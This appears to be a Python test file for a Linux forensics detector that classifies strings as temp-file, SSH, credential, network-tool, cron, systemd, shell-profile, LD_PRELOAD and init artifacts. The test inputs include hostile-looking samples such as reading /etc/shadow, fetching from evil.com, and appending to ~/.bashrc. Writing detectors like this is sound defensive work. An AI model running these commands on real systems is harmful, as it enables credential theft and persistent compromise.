"""Tests for kursak.linux.artifact_patterns and persistence_patterns."""

from kursak.linux.artifact_patterns import match_linux_artifacts
from kursak.linux.persistence_patterns import match_persistence_patterns


class TestArtifactPatterns:
    def test_temp_detection(self):
        result = match_linux_artifacts(["/tmp/backdoor", "/dev/shm/.hidden"])
        assert "temp" in result
        assert len(result["temp"]) == 2

    def test_proc_detection(self):
        result = match_linux_artifacts(["/proc/self/maps", "/proc/net/tcp"])
        assert "proc" in result

    def test_ssh_detection(self):
        result = match_linux_artifacts(["cat /root/.ssh/authorized_keys", "id_rsa"])
        assert "ssh" in result

    def test_credential_detection(self):
        result = match_linux_artifacts(["cat /etc/passwd", "/etc/shadow"])
        assert "credential" in result

    def test_no_match(self):
        result = match_linux_artifacts(["hello world", "version 1.0"])
        assert len(result) == 0

    def test_network_tool_detection(self):
        result = match_linux_artifacts(["wget http://evil.com", "curl -O payload"])
        assert "network_tool" in result


class TestPersistencePatterns:
    def test_cron_detection(self):
        result = match_persistence_patterns(["/etc/crontab", "/var/spool/cron/root"])
        assert "cron" in result

    def test_systemd_detection(self):
        result = match_persistence_patterns(
            ["/etc/systemd/system/evil.service", "systemctl enable evil"]
        )
        assert "systemd" in result

    def test_shell_profile_detection(self):
        result = match_persistence_patterns(["echo 'malware' >> ~/.bashrc"])
        assert "shell_profile" in result

    def test_preload_detection(self):
        result = match_persistence_patterns(["LD_PRELOAD=/tmp/evil.so", "/etc/ld.so.preload"])
        assert "preload" in result

    def test_init_detection(self):
        result = match_persistence_patterns(["/etc/rc.local", "/etc/init.d/backdoor"])
        assert "init" in result

    def test_no_match(self):
        result = match_persistence_patterns(["normal string", "hello"])
        assert len(result) == 0
